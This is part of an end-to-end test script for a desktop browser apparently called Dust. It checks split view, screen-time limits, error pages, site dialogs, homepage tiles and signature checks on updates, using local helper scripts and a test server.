  await test("sites that are closed during focus ask first, and open again in a break", async () => {
    await go(base + "/", "Home"); await send("time", { do: "in_focus", site: "https://www.fun.test/x", open: false, on: true }); await begin(1, 60);
    const leave = async () => run(await site(base + "/"), `location.href = "http://m.fun.test/second"`).catch(() => {});
    await leave(); await until("asked", async () => (await state()).focus.strayed === "m.fun.test"); await click("#stray-stay"); await until("stayed", async () => !(await state()).focus.strayed); same((await state()).address, base + "/", "here");
    await click("#pause-focus"); await until("paused", async () => (await state()).focus.paused); await leave(); await until("open in a pause", async () => { const s = await state(); return s.address.includes("m.fun.test") || s.view === "insecure"; }); await click("#leave-focus"); await until("left", async () => !(await state()).focus); await send("time", { do: "in_focus", site: "fun.test", open: false, on: false });
  });
  await test("only the page in front counts, once, and a used up limit covers the site", async () => {
    await go(base + "/", "Home"); await send("new_tab"); await go(base + "/busy", "Busy"); await send("show_view", { name: "time" }); await seen("counted", `spent?.days[spent.today]?.sites["${host}"]`);
    await run(await ui(), `openTime("overview")`); const total = () => ui().then(t => run(t, `spent.days[spent.today].sites["${host}"][0]`)); await send("time", { do: "show" }); await sleep(400); const at = await total(); await sleep(1200); await send("time", { do: "show" }); await sleep(200); same(await total(), at, "Dust's own pages don't count");
    await send("close_view"); await until("page", async () => (await state()).view === "web"); await send("time", { do: "show" }); await sleep(200); const from = await total(), start = Date.now(); await sleep(2500); await send("time", { do: "show" }); await sleep(150); const minutes = (await total() - from) / 60000, real = (Date.now() - start) / 1000; if (Math.abs(minutes - real) > 1.1) throw new Error(`${minutes} counted of ${real}`);
    await send("show_view", { name: "time" }); await seen("chart", `document.querySelectorAll("#time .column").length === 7 && document.querySelector("#time .used-row b")?.textContent === "${host}"`); await shot("time-week"); await click('[data-span="day"]'); await seen("hours", `document.querySelectorAll("#time .column").length === 24`); await shot("time-day");
    await run(await ui(), `document.querySelector("#time .kind").click()`); await seen("for fun now", `spent.fun.includes("${host}")`);
    await run(await ui(), `openTime("limits")`); await seen("form", `document.querySelector(".limit-new")`); await run(await ui(), `askTime("limit", { site: "${base}", minutes: 1 })`); await seen("limit", `spent.limits["${host}"] === 1`); await shot("time-limits");
    await send("close_view"); await until("covered", async () => (await state()).view === "enough"); await shot("time-enough"); await sleep(600); await clickText("Open it for the rest of today"); await until("open again", async () => (await state()).view === "web");
    await send("time", { do: "limit", site: host, minutes: 0 }); await seen("no limit", `!spent.limits["${host}"]`);
  });
  await test("screen time can be deleted, and turned off so that nothing counts", async () => {
    send("time", { do: "forget" }); await popupOpen("Delete all of your screen time"); await sleep(500); await pick("Delete"); await send("choose", { choice: { count_time: false } }); await until("off", async () => !(await state()).settings.count_time); await sleep(700); await send("time", { do: "show" }); await sleep(200);
    const days = await run(await ui(), "Object.values(spent.days).flatMap(d => Object.values(d.sites)).reduce((n, [ms]) => n + ms, 0)"); if (days > 2 * 60000) throw new Error("still " + days); await sleep(900); await send("time", { do: "show" }); await sleep(200); same(await run(await ui(), "Object.values(spent.days).flatMap(d => Object.values(d.sites)).reduce((n, [ms]) => n + ms, 0)"), days, "stands still");
    await send("show_view", { name: "time" }); await run(await ui(), `openTime("overview")`); await seen("says so", `$("time").innerText.includes("Screen time is off")`); await send("choose", { choice: { count_time: true } }); await send("close_view");
  });
  delete process.env.BROWSER_TEST_MINUTE_MS; delete process.env.BROWSER_TEST_LOOKED;
}
if (!withKeys && (!wantedPart || wantedPart === 18)) {
  part = 18;
  const hidden = target => run(target, "document.hidden");
  const still = async () => until("animations over", async () => run(await ui(), `!document.querySelector(".closing")`));
  if (wantedPart !== 18) { await stop(); await launch(); }
  const mouse = async (type, x, y) => cdp(await ui(), "Input.dispatchMouseEvent", { type, x, y, button: "left", buttons: type === "mouseReleased" ? 0 : 1, clickCount: 1 });
  const middle = selector => async () => run(await ui(), `(r => [r.x + r.width / 2, r.y + r.height / 2])(document.querySelector(${JSON.stringify(selector)}).getBoundingClientRect())`);
  const dragTo = async ([x, y], [a, b]) => { await mouse("mousePressed", x, y); for (let i = 1; i <= 5; i++) { await mouse("mouseMoved", x + (a - x) * i / 5, y + (b - y) * i / 5); await sleep(30); } await mouse("mouseReleased", a, b); };
  const wide = async part => run(await site(part), "innerWidth"), high = async part => run(await site(part), "innerHeight");
  await test("two tabs stand beside each other, each with its own page alive", async () => {
    await go(base + "/second", "Second"); await run(await site("/second"), "window.mark = 7"); const whole = await wide("/second"), first = (await state()).active;
    await send("new_tab"); await go(base + "/busy", "Busy"); const second = (await state()).active;
    await send("select_tab", { id: first }); await send("tab_menu", { id: second, x: 200, y: 30 }); await popupOpen("Show beside the open tab"); await pick("Show beside the open tab");
    await until("both shown", async () => (await state()).split?.parts.map(p => p.id).join() === [first, second].join() && !await hidden(await site("/second")) && !await hidden(await site("/busy")));
    await until("halves", async () => Math.abs(await wide("/second") - whole / 2) < 12 && Math.abs(await wide("/busy") - whole / 2) < 12); same(await run(await site("/second"), "window.mark"), 7, "page kept"); same((await state()).active, second, "active"); await shot("split-two");
    same(await run(await ui(), `[...document.querySelectorAll(".part .name")].map(n => n.textContent).join()`), "Second,Busy", "lines"); same(await run(await ui(), `document.querySelectorAll(".tab.split").length`), 2, "marked in the row");
  });
  await test("the gap changes the sizes, by mouse and by keys, and twice on it evens them", async () => {
    const before = await wide("/second"), [x, y] = await middle(".gap[role=separator]")(); await dragTo([x, y], [x - 200, y]); await until("smaller", async () => Math.abs(before - 200 - await wide("/second")) < 12);
    await run(await ui(), `document.querySelector(".gap[role=separator]").dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowRight", bubbles: true }))`); await until("a step", async () => await wide("/second") > before - 180);
    await run(await ui(), `document.querySelector(".gap[role=separator]").dispatchEvent(new MouseEvent("dblclick"))`); await until("even", async () => Math.abs(await wide("/second") - before) < 12);
    const [a, b] = await middle(".gap[role=separator]")(); await dragTo([a, b], [3, b]); await sleep(200); same((await state()).split.shares[0] >= .119, true, "never nothing"); await send("parts", { do: "shares", shares: [1, 1] });
  });
  await test("parts change places, turn, and give their place back", async () => {
    const [first, second] = (await state()).split.parts.map(p => p.id); await dragTo(await middle(`[data-part="${first}"] .name`)(), await middle(`[data-part="${second}"]`)());
    await until("changed", async () => (await state()).split.parts.map(p => p.id).join() === [second, first].join()); const tall = await high("/second");
    await send("parts", { do: "turn" }); await until("one below the other", async () => (await state()).split.stacked && await high("/second") < tall / 2 + 20); await shot("split-stacked"); await send("parts", { do: "turn" });
    await send("shortcut", { name: "split_view" }); await until("one page", async () => { const s = await state(); return !s.split && s.tabs.length === 2 && s.tabs.every(t => !t.split); }); await until("other hidden", async () => await hidden(await site("/busy")));
  });
  await test("the keys open a second part with the homepage, a link opens beside its page, and four are the most", async () => {
    await send("shortcut", { name: "split_view" }); await until("homepage beside", async () => { const s = await state(); return s.split?.parts.length === 2 && s.view === "start"; });
    const own = await run(await ui(), `(v => (p => [Math.abs(v.left - p.left) < 2, Math.abs(v.width - p.width) < 2, v.top > p.top])(document.querySelector(".part.active").getBoundingClientRect()))($("view").getBoundingClientRect())`); same(own, [true, true, true], "homepage in its part"); await shot("split-home");
    const s = await state(), web = s.split.parts.find(p => p.id !== s.active).id; await send("select_tab", { id: web }); await until("a word in the empty one", async () => run(await ui(), `!document.querySelector(".part:not(.active) .waits").hidden`));
    await send("parts", { do: "open" }); await until("three", async () => (await state()).split?.parts.length === 3); await go(base + "/link", "Link"); await send("parts", { do: "open" }); await until("four", async () => (await state()).split?.parts.length === 4); const tabs = (await state()).tabs.length;
    await send("parts", { do: "open" }); await until("no fifth", async () => (await state()).notice.startsWith("Four tabs")); same((await state()).tabs.length, tabs, "tabs"); await shot("split-four");
    const start = (await state()).split.parts.map(p => p.id); await send("close_tab", { id: start[3] }); await until("three left", async () => (await state()).split?.parts.length === 3 && (await state()).split.parts.some(p => p.id === undefined) === false);
    await send("parts", { do: "leave", tab: (await state()).split.parts[2].id }); await until("two left", async () => (await state()).split?.parts.length === 2 && (await state()).tabs.length === tabs - 1); await send("parts", { do: "end" });
    for (const t of (await state()).tabs.slice(1)) await send("close_tab", { id: t.id }); await until("one tab", async () => (await state()).tabs.length === 1); await still();
  });
  await test("a tab pulled out of the row goes beside a page when it is let go at its edge", async () => {
    const carry = (what, x = 0, y = 0) => same(execFileSync("powershell", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", path.join(import.meta.dirname, "carry.ps1"), "-ProcessId", child.pid, "-What", what, "-X", Math.round(x), "-Y", Math.round(y)]).toString().trim(), "done", what);
    await go(base + "/second", "Second"); await send("new_tab"); await go(base + "/busy", "Busy"); await run(await site("/busy"), "window.mark = 9"); const { tabs } = await state(), old = (await uis()).map(t => t.id), dpr = await run(await ui(), "devicePixelRatio"), size = await run(await ui(), "innerWidth");
    await send("tear_tab", { id: tabs[1].id, x: 60, y: 20 }); const added = await until("window", async () => (await uis()).find(t => !old.includes(t.id))); await until("tab in it", async () => run(added, "state?.tabs.length === 1")); front = (await uis()).findIndex(t => old.includes(t.id));
    carry("move", size * dpr / 2, 300 * dpr); await sleep(300); same((await state()).split, null, "nothing in the middle"); carry("move", (size - 30) * dpr, 300 * dpr); await until("room made", async () => (await state()).split?.parts.at(-1).id === 0); await shot("split-edge");
    carry("move", size * dpr / 2, 300 * dpr); await until("closed again", async () => !(await state()).split); carry("move", 30 * dpr, 300 * dpr); await until("room before", async () => (await state()).split?.parts[0].id === 0); carry("drop");
    await until("one window", async () => (await uis()).length === old.length); front = 0; await until("beside", async () => (await state()).split?.parts.map(p => p.id).join() === [tabs[1].id, tabs[0].id].join()); same(await run(await site("/busy"), "window.mark"), 9, "page kept");
  });
  await test("the parts come back after a restart, with their sizes", async () => {
    await send("parts", { do: "shares", shares: [3, 7] }); await until("sizes", async () => Math.abs((await state()).split.shares[0] - .3) < .01); await sleep(300); await stop(); await launch();
    await until("back", async () => { const s = await state(); return s.split?.parts.length === 2 && Math.abs(s.split.shares[0] - .3) < .01; }); await until("both load", async () => await site("/busy") && await site("/second") && !await hidden(await site("/busy")) && !await hidden(await site("/second")));
    await send("parts", { do: "end" });
  });
}
if (!withKeys && (!wantedPart || wantedPart === 17)) {
  part = 17;
  if (wantedPart !== 17) { await stop(); await launch(); }
  const failedView = async why => until(`failure "${why}"`, async () => { const s = await state(); if (s.view === "failed" && s.failed.why === why && !s.loading) return s; throw new Error(JSON.stringify([s.view, s.failed, s.loading])); });
  await test("an address without a website gets Dust's own page, which can try again and go back", async () => {
    await go(base, "Home"); await send("go", { text: "https://nowhere.invalid/x" }); const s = await failedView("name"); same(s.address, "https://nowhere.invalid/x", "address");
    same(await run(await ui(), `document.querySelector(".failed h1").textContent`), "There is no website at nowhere.invalid", "words"); await shot("failed-name");
    await run(await ui(), `document.querySelector(".failed .primary").click()`); await failedView("name"); await sleep(300);
    await clickText("Go back"); await until("back", async () => { const s = await state(); return s.view === "web" && s.address === base + "/"; });
  });
  await test("a closed door, a cut line and an empty answer have words of their own", async () => {
    await send("go", { text: "http://localhost:59998/closed" }); await failedView("refused"); await send("go", { text: base + "/broken" }); await until("cut", async () => { const s = await state(); return s.view === "failed" && ["broken", "answer", "other"].includes(s.failed.why) && !s.loading; });
    await send("go", { text: base + "/empty-500" }); const s = await failedView("answer"); same(s.failed.http, 500, "number");
    await send("go", { text: base + "/own-404" }); await until("the site's own page stays", async () => { const s = await state(); return s.view === "web" && s.tabs.find(t => t.id === s.active).title === "Own 404"; }); await go(base + "/second", "Second");
  });
  await test("a site's alert, question and box are Dust's, and the page gets the answer", async () => {
    await go(base + "/says", "Says"); const t = await site(base + "/says"); const asked = async (what, words) => { await run(t, `setTimeout(() => { got = ${what}; done = true; }, 10); done = false; 0`); await until("asked", async () => (await state()).prompt?.text === words); await sleep(600); };
    const answered = async () => until("answered", async () => await run(t, "done")).then(() => run(t, "got"));
    await asked(`alert("Hello <b>you</b>")`, "Hello <b>you</b>"); await shot("dialog"); same(await run(await ui(), `document.querySelectorAll("#dialog button").length`), 1, "one button"); await run(await ui(), `document.querySelector("#dialog .primary").click()`); await answered();
    await asked(`confirm("Sure?")`, "Sure?"); await run(await ui(), `[...document.querySelectorAll("#dialog button")].find(b => b.textContent === "Cancel").click()`); same(await answered(), false, "no");
    await asked(`prompt("Name?", "Ann")`, "Name?"); await run(await ui(), `document.querySelector("#dialog input").value = "Bob"; document.querySelector("#dialog .primary").click()`); same(await answered(), "Bob", "typed");
    await asked(`confirm("Again?")`, "Again?"); await run(await ui(), `[...document.querySelectorAll("#dialog button")].find(b => b.textContent.startsWith("No more")).click()`); await answered();
    await run(t, `setTimeout(() => { got = confirm("Silent"); done = true; }, 10); done = false; 0`); same(await answered(), false, "not asked any more"); same((await state()).prompt, null, "nothing shown");
  });
  await test("a server that wants a name and a password is asked for in Dust's own box", async () => {
    await send("go", { text: base + "/member" }); await until("asked", async () => (await state()).prompt?.kind === "sign_in"); await sleep(600);
    await run(await ui(), `{ const [a, b] = document.querySelectorAll("#dialog input"); a.value = "ann"; b.value = "word"; document.querySelector("#dialog .primary").click(); }`); await until("inside", async () => { const s = await state(); return s.tabs.find(t => t.id === s.active).title === "Member"; });
  });
  await test("the menu of the window's bar is Dust's, and its lines work", async () => {
    await run(await ui(), `document.querySelector("#strip").dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 600, clientY: 10 }))`); await popupOpen("Reopen closed tab");
    await pick("Name this window"); await until("box", async () => inMenu(`document.querySelector("#root input")?.placeholder === "Name of this window"`)); await inMenu(`{ const b = document.querySelector("#root input"); b.value = "Work"; b.dispatchEvent(new Event("input", { bubbles: true })); }`); await sleep(400); await send("frame_menu", { x: 300, y: 10 }); await popupOpen("Bookmark all tabs"); await pick("Bookmark all tabs");
    await until("told", async () => /bookmarked/.test((await state()).notice)); const n = (await state()).tabs.length; await send("frame_menu", { x: 300, y: 10 }); await popupOpen("New tab"); await pick("New tab"); await until("tab", async () => (await state()).tabs.length === n + 1);
  });
  await test("a right click on the bar where Windows moves the window opens Dust's menu", async () => {
    await go(base, "Home"); const out = execFileSync("powershell", ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", path.join(import.meta.dirname, "bar.ps1"), "-P", child.pid]).toString(); try { await popupOpen("Reopen closed tab"); } catch { throw new Error(out); }
    same(/menus (\d+) -> \1/.test(out), true, "no menu of Windows " + out); await popupKey("Escape", 27); await popupGone();
  });
  const own = async () => run(await ui(), `[...document.querySelectorAll("#own-sites .tile:not(.add) .open")].map(b => b.lastChild.textContent)`);
  await test("the homepage begins without a clock, bookmarks and frequent sites, and is remembered as a tab", async () => {
    await send("shortcut", { name: "new_tab" }); await until("home", async () => (await state()).view === "start"); const s = await state(); same([s.look.clock, s.look.home_bookmarks, s.settings.frequent], [false, false, false], "off at first");
    const n = s.tabs.length, at = s.tabs.findIndex(t => t.id === s.active); await sleep(400); await stop(); await launch(); const after = await state(); same([after.tabs.length, after.tabs.findIndex(t => t.id === after.active), after.view], [n, at, "start"], "after a restart");
  });
  await test("a tab goes to the homepage with one press, and a site there gets a name, a picture and another place", async () => {
    await go(base + "/icon", "Icon"); await sleep(400); const id = (await state()).active; await send("tab_menu", { id, x: 100, y: 20 }); await popupOpen("Add to homepage"); await pick("Add to homepage"); await until("told", async () => (await state()).notice === "Icon is on your homepage now.");
    await go(base + "/second", "Second"); await go(base + "/box", "Box"); await send("shortcut", { name: "home" }); await until("there with its picture", async () => run(await ui(), `!!document.querySelector("#own-sites .tile img")`)); same(await own(), ["Icon"], "sites");
    await click("#add-site"); await until("ideas", async () => run(await ui(), `$("site-ideas").children.length > 0`)); await shot("add-site"); await run(await ui(), `$("site-ideas").children[0].click()`); await until("second", async () => (await own()).length === 2);
    await run(await ui(), `send("site_put", { old: null, name: "Third", url: "example.com" })`); await until("third", async () => (await own()).length === 3); await sleep(300);
    const spots = await run(await ui(), `[...document.querySelectorAll("#own-sites .tile:not(.add) .face")].map(n => { const r = n.getBoundingClientRect(); return [r.x + r.width / 2, r.y + r.height / 2]; })`), t = await ui(), before = await own();
    const mouse = (type, [x, y]) => cdp(t, "Input.dispatchMouseEvent", { type, x, y, button: "left", buttons: type === "mouseReleased" ? 0 : 1, clickCount: 1 });
    await mouse("mousePressed", spots[2]); for (let i = 1; i <= 8; i++) { await mouse("mouseMoved", [spots[2][0] + (spots[0][0] - spots[2][0]) * i / 8, spots[2][1]]); await sleep(20); } await shot("carry-site"); await mouse("mouseReleased", spots[0]);
    await until("moved", async () => same(await own(), [before[2], before[0], before[1]], "order") ?? true); await sleep(300); same((await state()).view, "start", "nothing opened"); await stop(); await launch(); await send("shortcut", { name: "home" }); await until("kept", async () => same(await own(), [before[2], before[0], before[1]], "order") ?? true);
    await run(await ui(), `{ const c = document.createElement("canvas"); c.width = c.height = 8; send("site_picture", { url: "https://example.com/", picture: c.toDataURL("image/png") }); }`); await until("own picture", async () => run(await ui(), `!!document.querySelector('#own-sites [data-url="https://example.com/"] .face.own img')`));
    await run(await ui(), `document.querySelector('#own-sites [data-url="https://example.com/"]').dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 300, clientY: 300 }))`); await popupOpen("Remove from homepage"); await pick("Edit"); await until("dialog", async () => run(await ui(), `$("site").open && !$("site-own-picture").hidden`)); await shot("edit-site");
    await run(await ui(), `$("site-own-picture").click()`); await until("its own again", async () => run(await ui(), `!document.querySelector("#own-sites .face.own") && $("site-own-picture").hidden && $("site").open`)); await click("#site-cancel");
    await run(await ui(), `document.querySelector('#own-sites .tile').dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 300, clientY: 300 }))`); await popupOpen("Remove from homepage"); await pick("Remove from homepage"); await until("gone", async () => (await own()).length === 2);
  });
  await test("a second start opens a tab, and a link from another program", async () => {
    const again = (...args) => new Promise(r => spawn(exe, ["--data-dir", dir, ...args], { env: { ...process.env, BROWSER_TEST_BACKGROUND: "1" } }).on("exit", r));
    const n = (await state()).tabs.length; await again("--new-tab"); await until("tab", async () => (await state()).tabs.length === n + 1); await again(base + "/article"); await until("link", async () => (await state()).address.endsWith("/article"));
  });
}
if (!withKeys && (!wantedPart || wantedPart === 20)) {
  part = 20;
  if (wantedPart !== 20) { await stop(); await launch(); }
  const settingsAt = async name => { await send("shortcut", { name: "settings" }); await until("settings", async () => run(await ui(), `!!$("options")`)); await run(await ui(), `openSection("${name}")`); };
  const update = async () => (await state()).update, look = async () => { const n = releaseAsks; await send("update", { do: "check" }); await until("asked", () => releaseAsks > n); await sleep(200); return until("looked", async () => { const u = await update(); return !u.busy && u; }); };
  const folder = path.join(dir, "Update"), begun = path.join(folder, "begun.json"), told = JSON.parse;
  // As a person closes it. The other tests only stop the program.
  const leave = async () => { const mine = child; mine.stopping = true; await send("shortcut", { name: "close_window" }).catch(() => {}); await until("all closed", () => mine.exitCode !== null, 15000); sockets.clear(); await released(); };
  await test("without releases, and with ones that nobody signed or somebody changed, nothing is loaded", async () => {
    await go(base, "Home"); same((await look()).said, "none", "no releases"); await settingsAt("updates"); await until("told", async () => run(await ui(), `$("options").textContent.includes("No version has been published yet.")`));
    publish("7.0.0", "", { key: generateKeyPairSync("ec", { namedCurve: "P-256" }).privateKey }); same([(await look()).said, (await update()).there], ["wrong", null], "someone else's key");
    releases = []; publish("7.1.0", "", { spoil: true }); same((await look()).said, "wrong", "changed file"); releases = []; publish("7.2.0", "", { says: "7.3.0" }); same((await look()).said, "wrong", "another version");
    releases = []; publish("0.1.0", ""); same((await look()).said, "newest", "older"); same(fs.readdirSync(folder), ["update.json"], "files");
  });
  await test("a signed release is loaded, told at the top, and started only when it is still whole", async () => {
    releases = []; publish("8.0.0", "- Faster\n- Calmer"); publish("9.0.0-beta.1", "Early"); const u = await look(); same([u.there.version, u.there.ready, u.ask], ["8.0.0", true, "update"], "ready");
    await until("line", async () => run(await ui(), `!$("suggest").hidden && $("suggest-text").textContent.includes("8.0.0")`)); await until("notes", async () => run(await ui(), `$("update-news").textContent.includes("Calmer")`)); await shot("updates");
    const file = path.join(folder, "DustSetup-x64.exe"), good = fs.readFileSync(file); fs.writeFileSync(file, "something else"); await click("#suggest-yes"); await until("refused", async () => /couldn't be started/.test((await state()).notice)); same(fs.existsSync(begun), false, "not started");
    fs.writeFileSync(file, good); await click("#suggest-yes"); const line = await until("begun", () => fs.existsSync(begun) && told(fs.readFileSync(begun, "utf8"))); same([line[0] === file, line.includes("--update"), line[line.indexOf("--reopen") + 1]], [true, true, (await state()).profile.id], "how"); fs.rmSync(begun);
    await run(await ui(), `$("update-channel").value = "beta"; $("update-channel").dispatchEvent(new Event("change"))`); await until("beta", async () => (await update()).there?.version === "9.0.0-beta.1"); await run(await ui(), `$("update-channel").value = "stable"; $("update-channel").dispatchEvent(new Event("change"))`); await until("stable again", async () => (await update()).there?.version === "8.0.0");
  });
  await test("closing Dust puts a loaded version in, unless updates only tell", async () => {
    await leave(); const line = await until("begun", () => fs.existsSync(begun) && told(fs.readFileSync(begun, "utf8"))); same([line.includes("--when-closed"), line.includes("--reopen")], [true, false], "how"); fs.rmSync(begun);
    await launch(); await until("still ready", async () => (await update()).there?.ready); await send("update", { do: "how", how: "tell" }); await until("tell", async () => (await update()).how === "tell"); await leave(); await sleep(300); same(fs.existsSync(begun), false, "only told");
  });
  await test("a version that did not work here is named, and not offered again by itself", async () => {
    fs.writeFileSync(path.join(folder, "report.json"), JSON.stringify({ ok: false, back: false, version: "8.0.0", why: "x" })); await launch(); await until("told", async () => run(await ui(), `$("suggest-text").textContent.includes("earlier version is back")`)); same([(await update()).there, fs.existsSync(path.join(folder, "report.json"))], [null, false], "refused");
    await click("#suggest-later"); await until("gone", async () => run(await ui(), `$("suggest").hidden`)); await send("update", { do: "how", how: "auto" });
    fs.mkdirSync(path.join(dir, "home"), { recursive: true }); fs.writeFileSync(path.join(dir, "home", "dust-before.exe"), "x"); fs.writeFileSync(path.join(dir, "home", "dust-before.txt"), "0.8.0"); await send("reload"); await settingsAt("updates"); await until("way back", async () => run(await ui(), `$("options").textContent.includes("Go back to 0.8.0")`));
    await send("update", { do: "back" }); await popupOpen("Go back"); await sleep(500); await pick("Go back"); const line = await until("begun", () => fs.existsSync(begun) && told(fs.readFileSync(begun, "utf8"))); same(line.includes("--back"), true, "how");
  });
  await test("Dust suggests itself as the usual browser, and waits when told to", async () => {
    await stop(); process.env.BROWSER_TEST_DEFAULT = "other"; await launch(); await until("line", async () => run(await ui(), `!$("suggest").hidden && $("suggest-yes").textContent === "Choose Dust"`)); await shot("suggest-default"); await click("#suggest-later"); await until("gone", async () => run(await ui(), `$("suggest").hidden`));
    await stop(); await launch(); same((await update()).ask, "", "waits"); await send("choose", { choice: { default_after: 0 } }); await until("again", async () => (await update()).ask === "default"); await click("#suggest-never"); await until("gone for good", async () => (await update()).ask === "");
    await settingsAt("updates"); same(await run(await ui(), `$("options").textContent.includes("Choose Dust")`), true, "still in the settings"); await stop(); process.env.BROWSER_TEST_DEFAULT = "ours"; await launch(); await settingsAt("updates"); await until("ours", async () => run(await ui(), `$("options").textContent.includes("Dust is your default browser.")`)); delete process.env.BROWSER_TEST_DEFAULT;
  });
}
} catch (e) { failed++; console.log(e.message); } finally {
  await stop();
  for (const f of fs.readdirSync(downloads)) if (f.includes(String(stamp))) fs.rmSync(path.join(downloads, f), { force: true });
  fs.rmSync(dir, { recursive: true, force: true, maxRetries: 20, retryDelay: 250 });
  server.closeAllConnections(); server.close(); silent.close();
}
console.log(failed ? `${failed} FAILED` : "all passed");
process.exit(failed ? 1 : 0);
